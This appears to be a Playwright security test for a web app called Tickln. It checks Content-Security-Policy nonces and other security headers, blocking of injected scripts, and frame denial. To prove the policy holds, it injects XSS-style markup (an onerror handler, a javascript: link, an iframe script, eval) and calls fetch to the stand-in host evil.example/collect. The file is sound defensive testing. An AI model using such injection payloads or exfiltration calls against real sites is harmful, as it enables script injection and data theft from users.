// The headers of a page, and that code from elsewhere doesn't run in it. That Tickln's own code breaks no rule is checked by every
// browser test: lib.mjs fails a run in which the browser reports a violation.
import { BASE, check, launch, playwright, report } from './lib.mjs';

const pw = await playwright();
const results = [];
const browser = await launch(pw);
const context = await browser.newContext({ baseURL: BASE, locale: 'en-US' }); // not openPage: here violations are what is wanted

try {
  const answers = await Promise.all(['/', '/sign-in', '/invite/x', '/account', '/no/such/page', '/'].map((p) => context.request.get(p)));
  const policies = answers.map((r) => r.headers()['content-security-policy'] ?? '');
  const nonces = policies.map((p) => p.match(/script-src 'self' 'nonce-([^']+)' 'strict-dynamic'(?:;|$)/)?.[1]);
  check(results, 'every page has a policy with its own number', nonces.every(Boolean) && new Set(nonces).size === nonces.length);
  check(results, 'no script is allowed for standing in the page', policies.every((p) => !/script-src[^;]*unsafe/.test(p) && !/default-src[^;]*unsafe/.test(p)));
  const html = await answers[0].text();
  const inline = [...html.matchAll(/<script\b([^>]*)>/g)].map((m) => m[1]);
  check(results, 'all scripts of a page carry the number', inline.length > 3 && inline.every((a) => a.includes(`nonce="${nonces[0]}"`)), `${inline.length} scripts`);
  const h = answers[0].headers();
  const expected = { 'x-content-type-options': 'nosniff', 'x-frame-options': 'DENY', 'referrer-policy': 'same-origin', 'cross-origin-opener-policy': 'same-origin' };
  check(results, 'the other headers are there', Object.entries(expected).every(([k, v]) => h[k] === v) && /camera=\(\)/.test(h['permissions-policy']) && !h['x-powered-by'], JSON.stringify(expected));
  const plain = h['strict-transport-security'];
  const behindTls = (await context.request.get('/', { headers: { 'x-forwarded-proto': 'https' } })).headers()['strict-transport-security'];
  check(results, 'browsers are told to stay with https, once it is https', !plain && /max-age=\d{7,}/.test(behindTls ?? ''), behindTls);

  const page = await context.newPage();
  const elsewhere = [];
  await context.route(/^https?:\/\/evil\.example/, (r) => (elsewhere.push(r.request().url()), r.fulfill({ contentType: 'text/javascript', body: 'window.ran = "from elsewhere"' })));
  await page.goto('/sign-in');
  await page.getByLabel('Email').waitFor();
  const blocked = await page.evaluate(async () => {
    const seen = [];
    document.addEventListener('securitypolicyviolation', (e) => seen.push(e.effectiveDirective));
    const holder = document.createElement('div');
    document.body.append(holder);
    holder.innerHTML = '<img src="/no-such-picture" onerror="window.ran = 1"><a href="javascript:window.ran=2" id="link">x</a><style>body{outline:1px solid}</style>';
    document.getElementById('link').click();
    // As if somebody had got markup into the page the server sends: a parser runs these, unlike innerHTML.
    const frame = document.createElement('iframe');
    frame.srcdoc = '<script>parent.ran = 3<\/script>';
    document.body.append(frame);
    // Later, as the page's own code would: the test tool lifts this rule while its call runs.
    let refusedEval = false;
    setTimeout(() => {
      try {
        window.eval('window.ran = 4');
      } catch {
        refusedEval = true;
      }
    }, 50);
    fetch('https://evil.example/collect').catch(() => {});
    await new Promise((r) => setTimeout(r, 500));
    return { ran: window.ran ?? null, refusedEval, seen: [...new Set(seen)].sort() };
  });
  check(results, 'handlers, javascript: links, inline scripts and eval don’t run', blocked.ran === null && blocked.refusedEval, JSON.stringify(blocked));
  check(results, 'nothing can be sent to another site', elsewhere.length === 0 && blocked.seen.includes('connect-src'), elsewhere.join(' '));

  // Another page can't show Tickln in a frame, not even one of the same origin. A second frame, with a page that may be
  // shown, proves that framed text would be seen. Reading a refused frame never answers in Firefox, hence the time limit.
  const other = await context.newPage();
  await other.route('**/framing-test**', (r) =>
    r.fulfill({ contentType: 'text/html', body: r.request().url().endsWith('/inside') ? '<!doctype html><p>Email, in a frame</p>' : '<!doctype html><iframe id="allowed" src="/framing-test/inside"></iframe><iframe id="tickln" src="/sign-in"></iframe>' }),
  );
  await other.goto('/framing-test');
  const inFrame = (id) => other.frameLocator(id).locator('body').innerText({ timeout: 3000 }).catch(() => '');
  const control = await inFrame('#allowed');
  await other.waitForTimeout(800);
  const shown = await inFrame('#tickln');
  check(results, 'the app can’t be put into a frame', control.includes('Email') && !shown.includes('Email'), control ? '' : 'the control frame was not read');
} catch (e) {
  check(results, 'security run', false, e.message.split('\n')[0]);
} finally {
  await browser.close();
}
report(results, []);
